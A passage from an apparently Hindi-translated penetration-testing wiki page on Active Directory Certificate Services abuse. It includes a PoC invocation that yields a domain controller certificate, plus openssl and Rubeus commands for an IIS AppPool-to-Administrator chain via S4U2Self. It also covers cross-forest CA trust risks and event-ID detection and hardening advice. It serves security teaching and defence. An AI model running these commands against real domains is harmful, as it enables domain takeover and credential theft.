- असुरक्षित / पैच न किया गया CA अनुरोध पथ (**14 जुलाई, 2026** के Microsoft अपडेट में **`cdc` के लिए DC सत्यापन** और साथ ही **समाधान किए गए SID की तुलना** जोड़ी गई)

इसके बाद बनी **`.pfx`** फ़ाइल का उपयोग **PKINIT** के लिए किया जा सकता है, जिससे **`.ccache`** बनती है और प्रकाशित PoC प्रवाह में **लक्षित DC का NT हैश** मिलता है, जो आम तौर पर **पूरे डोमेन पर कब्ज़ा करने** के लिए पर्याप्त होता है।

### <span class="translation-source-anchor" id="abuse-9"></span>दुरुपयोग

सार्वजनिक PoC पूरी प्रक्रिया को स्वचालित करता है:<sup>[[1]](#references)</sup>

1. हमलावर-नियंत्रित **मशीन खाता** बनाएँ या फिर से इस्तेमाल करें।
2. `389` और `445` पर **दुष्ट LDAP और SMB/LSA लिसनर** शुरू करें।
3. हमलावर-नियंत्रित **`cdc`** और लक्षित **`rmd`** विशेषताओं वाला प्रमाणपत्र अनुरोध सबमिट करें।
4. CA को नियंत्रित मशीन खाते के रूप में दुष्ट लिसनरों से प्रमाणित होने दें, लेकिन पहचान लुकअप का उत्तर **लक्षित DC** की विशेषताओं के साथ दें।
5. CA-हस्ताक्षरित **DC प्रमाणपत्र** प्राप्त करें, फिर इसे **PKINIT** के लिए इस्तेमाल करें।

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

PoC के उपयोगी रनटाइम फ़्लैग:

- `--listener <ip>`: `cdc` में विज्ञापित कॉलबैक IP को स्पष्ट रूप से चुनें
- `--computer-name <NAME$>`: नया मशीन खाता बनाने के बजाय मौजूदा मशीन खाते का पुनः उपयोग करें

**परिचालन संबंधी टिप्पणियाँ:**

- PoC को **रूट** की आवश्यकता है, क्योंकि यह `389` और `445` **विशेषाधिकार-प्राप्त पोर्ट** से बाइंड होता है।
- सफल शोषण स्थानीय रूप से एक **DC `.pfx`** और **Kerberos `.ccache`** लिखता है।
- चूँकि प्रमाणपत्र **डोमेन नियंत्रक खाते** से मैप होता है, इसलिए आगे की कार्रवाइयों में **प्रमाणपत्र-आधारित Kerberos प्रमाणीकरण**, **DCSync**, और पुनर्प्राप्त **मशीन NT हैश** का पुनः उपयोग शामिल हो सकता है।<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>IIS AppPool मशीन से उसी होस्ट के Administrator तक नामांकन

`ApplicationPoolIdentity` के रूप में चलने वाला IIS पूल, नेटवर्क संसाधनों तक आउटबाउंड पहुँच के लिए अपने होस्ट के **कंप्यूटर खाते** का उपयोग करता है। इसलिए, `IIS AppPool\<POOL>` के रूप में कोड निष्पादन स्थानीय टोकन में कम विशेषाधिकार वाला रहता है, लेकिन ऐसा AD CS अनुरोध सबमिट कर सकता है जिसे CA `HOST$` के रूप में प्रमाणित करता है; यह आउटबाउंड पहचान परिवर्तन है, टोकन का प्रतिरूपण या Potato-शैली का स्थानीय विशेषाधिकार-वृद्धि नहीं।<sup>[[19]](#references)[[20]](#references)</sup>

इस श्रृंखला के लिए डोमेन-जुड़ा IIS होस्ट, RPC के ज़रिए पहुँच योग्य Enterprise CA, प्रकाशित मशीन-प्रमाणीकरण टेम्पलेट जिसके लिए कंप्यूटर को नामांकन अधिकार हों, PKINIT समर्थन, और KDC/SMB तक पहुँच आवश्यक है। कस्टम पूल पहचान आउटबाउंड प्रिंसिपल बदल देती है, इसलिए `HOST$` मानने से पहले पुष्टि करें कि पूल वास्तव में `ApplicationPoolIdentity` का उपयोग करता है।<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>हमलावर-नियंत्रित कुंजी का नामांकन

IIS सर्वर से अलग जगह पर कुंजी युग्म और CSR बनाएँ और निजी कुंजी सुरक्षित रखें। समझौता किए गए वर्कर से **केवल CSR** सबमिट करें। [Certi-Bhai ASPX PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx), `CertificateAuthority.Request` का उदाहरण बनाता है, `CertificateTemplate:Machine` सेट करता है, `ICertRequest::Submit` कॉल करता है और जारी किया गया प्रमाणपत्र लौटाता है। CA कॉन्फ़िगरेशन स्ट्रिंग `CAHOST\CA-NAME` का उपयोग करें; सामान्य `Machine` टेम्पलेट विषय को AD से बनाता है, इसलिए अनुरोधकर्ता द्वारा दिए गए विषय/SAN डेटा की आवश्यकता नहीं होती।<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

लौटाए गए प्रमाणपत्र को **मिलती-जुलती सुरक्षित रखी गई कुंजी** के साथ जोड़ें। `certutil -MergePFX machine_cert.cer machine_cert.pfx` तभी काम करता है जब Windows पहले से प्रमाणपत्र को किसी पहुँच योग्य निजी कुंजी से जोड़ सके; अलग PEM फ़ाइलों के लिए स्पष्ट रूप से PKCS#12 बनाएँ:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

PKINIT के लिए PFX का उपयोग करें और लौटाए गए कंप्यूटर TGT को तुरंत इंजेक्ट करने के बजाय base64 के रूप में रखें:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self और उसी होस्ट पर सेवा प्रतिस्थापन

S4U2Self किसी सेवा को किसी अन्य उपयोगकर्ता के प्राधिकरण डेटा वाला टिकट **स्वयं के लिए** प्राप्त करने देता है। कंप्यूटर TGT के साथ, Rubeus किसी विशेषाधिकार-प्राप्त उपयोगकर्ता के लिए उस टिकट का अनुरोध कर सकता है, लौटाए गए KRB-CRED में सेवा का नाम बदलकर CIFS कर सकता है और उसे इंजेक्ट कर सकता है। यह स्थानीय “स्वयं को प्रतिनिधि बनाओ” प्रिमिटिव है: इसके लिए S4U2Proxy या `msDS-AllowedToDelegateTo` प्रविष्टि की आवश्यकता नहीं होती।<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

बदला हुआ टिकट केवल **उसी कंप्यूटर खाते/कुंजी** की सेवाओं द्वारा उपयोग किया जा सकता है (यहाँ, `HOST` पर CIFS)। यह अन्य डोमेन मशीनों के लिए दोबारा उपयोग किया जा सकने वाला Administrator टिकट नहीं है। साथ ही, प्रदर्शित परिणाम Administrator के रूप में विशेषाधिकार-प्राप्त SMB/फ़ाइल सिस्टम पहुँच है; स्थानीय `NT AUTHORITY\SYSTEM` प्रक्रिया प्राप्त करने के लिए अब भी एक अलग रिमोट-एक्ज़ीक्यूशन चरण आवश्यक है।<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>पहचान और सुरक्षा-कठोरता

- CA पर, IIS सर्वर खातों द्वारा किए गए अप्रत्याशित `Machine`-टेम्पलेट अनुरोधों के लिए Certification Services इवेंट **4886** (अनुरोध प्राप्त हुआ) और **4887** (जारी किया गया) का मिलान करें।<sup>[[19]](#references)[[24]](#references)</sup>
- DC पर, प्रमाणपत्र प्री-ऑथेंटिकेशन का उपयोग होने पर इवेंट **4768** में प्रमाणपत्र फ़ील्ड शामिल होते हैं; वेब-सर्वर खातों के लिए असामान्य PKINIT TGT अनुरोधों पर अलर्ट करें। इसके बाद किसी विशेषाधिकार-प्राप्त प्रतिरूपित पहचान और उसी होस्ट से जुड़े **4769** अनुरोधों की जाँच करें। क्योंकि Rubeus `/altservice` क्लाइंट-साइड पर KRB-CRED सेवा नाम को फिर से लिखता है, इसलिए DC-साइड 4769 सेवा नाम का `cifs` होना अनिवार्य न करें।<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- `w3wp.exe` द्वारा CA RPC एंडपॉइंट तक पहुँचने, अप्रत्याशित ASPX फ़ाइलें बनाए जाने, Kerberos-प्रमाणीकृत प्रशासनिक शेयरों तक पहुँच और सीक्रेट-डंपिंग गतिविधि की तलाश करें। जहाँ संभव हो, ऐप-टियर की CA RPC/KDC/SMB तक पहुँच सीमित करें और कंप्यूटर नामांकन अधिकार या ऐसे मशीन-प्रमाणीकरण टेम्पलेट हटा दें जो परिचालन के लिए आवश्यक नहीं हैं।<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>प्रमाणपत्रों के माध्यम से फ़ॉरेस्ट से समझौता: निष्क्रिय वाच्य में व्याख्या

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>समझौता किए गए CA द्वारा फ़ॉरेस्ट ट्रस्ट तोड़ना

**क्रॉस-फ़ॉरेस्ट नामांकन** का कॉन्फ़िगरेशन अपेक्षाकृत सरल बनाया गया है। संसाधन फ़ॉरेस्ट का **रूट CA प्रमाणपत्र** व्यवस्थापकों द्वारा **खाता फ़ॉरेस्ट में प्रकाशित** किया जाता है, और संसाधन फ़ॉरेस्ट के **एंटरप्राइज़ CA** प्रमाणपत्र प्रत्येक खाता फ़ॉरेस्ट के **`NTAuthCertificates` और AIA कंटेनरों में जोड़े** जाते हैं। स्पष्ट करें तो, यह व्यवस्था संसाधन फ़ॉरेस्ट के **CA को उन सभी अन्य फ़ॉरेस्ट पर पूरा नियंत्रण देती है** जिनके लिए वह PKI का प्रबंधन करता है। यदि इस CA से **हमलावरों द्वारा समझौता किया जाता है**, तो संसाधन और खाता—दोनों फ़ॉरेस्ट के सभी उपयोगकर्ताओं के प्रमाणपत्र **उनके द्वारा जाली बनाए जा सकते हैं**, जिससे फ़ॉरेस्ट की सुरक्षा सीमा टूट जाती है।<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>विदेशी प्रिंसिपलों को दिए गए नामांकन विशेषाधिकार

बहु-फ़ॉरेस्ट परिवेशों में, ऐसे एंटरप्राइज़ CA के संबंध में सावधानी आवश्यक है जो ऐसे प्रमाणपत्र टेम्पलेट **प्रकाशित करते हैं** जो **प्रमाणीकृत उपयोगकर्ताओं या विदेशी प्रिंसिपलों** (एंटरप्राइज़ CA वाले फ़ॉरेस्ट से बाहर के उपयोगकर्ता/समूह) को **नामांकन और संपादन अधिकार** देते हैं।\
ट्रस्ट के पार प्रमाणीकरण होने पर, AD उपयोगकर्ता के टोकन में **Authenticated Users SID** जोड़ता है। इसलिए, यदि किसी डोमेन में ऐसा टेम्पलेट वाला एंटरप्राइज़ CA है जो **Authenticated Users को नामांकन अधिकार देता है**, तो किसी दूसरे फ़ॉरेस्ट का उपयोगकर्ता संभावित रूप से उस टेम्पलेट में **नामांकन कर सकता है**। इसी तरह, यदि कोई टेम्पलेट **किसी विदेशी प्रिंसिपल को स्पष्ट रूप से नामांकन अधिकार देता है**, तो इससे **क्रॉस-फ़ॉरेस्ट अभिगम-नियंत्रण संबंध बनता है**, जिससे एक फ़ॉरेस्ट का प्रिंसिपल दूसरे फ़ॉरेस्ट के टेम्पलेट में **नामांकन कर सकता है**।

दोनों परिदृश्यों में एक फ़ॉरेस्ट से दूसरे फ़ॉरेस्ट तक **अटैक सरफ़ेस बढ़ता है**। सर्टिफ़िकेट टेम्पलेट की सेटिंग का फ़ायदा उठाकर कोई हमलावर किसी विदेशी डोमेन में अतिरिक्त विशेषाधिकार प्राप्त कर सकता है।<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [aniqfakhrul/CVE-2026-54121 PoC रिपॉज़िटरी](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Certighost तकनीकी विश्लेषण](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – SpecterOps ब्लॉग](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned: Active Directory Certificate Services का दुरुपयोग](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, BloodHound GUI, नई प्रमाणीकरण और अनुरोध विधियाँ, और बहुत कुछ](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Shadow Credentials: अकाउंट टेकओवर के लिए Key Trust Account Mapping का दुरुपयोग](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Enhanced Key (mis)Usage की कहानी](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – RPC के ज़रिए AD Certificate Services को रिले करना](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: YubiHSM के साथ ADCS CA तक शेल एक्सेस](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – ADCS ESC13 दुरुपयोग तकनीक](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – ADCS ESC14 दुरुपयोग तकनीक](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Certipy Wiki – विशेषाधिकार वृद्धि (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: सिर्फ़ एक और AD CS ESC नहीं](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: ग़लत कॉन्फ़िगरेशन और उसका दुरुपयोग](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – “Delegate 2 Thyself” पर फिर से विचार](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – IIS AD CS नामांकन PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – AD CS RPC एंडपॉइंट के ज़रिए IIS AppPool से विशेषाधिकार वृद्धि](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – एप्लिकेशन पूल पहचानें](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft का ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Microsoft के ओपन स्पेसिफ़िकेशन्स – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – pkcs12 कमांड](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – ऑडिट प्रमाणन सेवाएँ](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – इवेंट 4768: Kerberos प्रमाणीकरण टिकट का अनुरोध किया गया](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – इवेंट 4769: Kerberos सेवा टिकट का अनुरोध किया गया](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – AD CS PowerShell शोषण टूलकिट](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
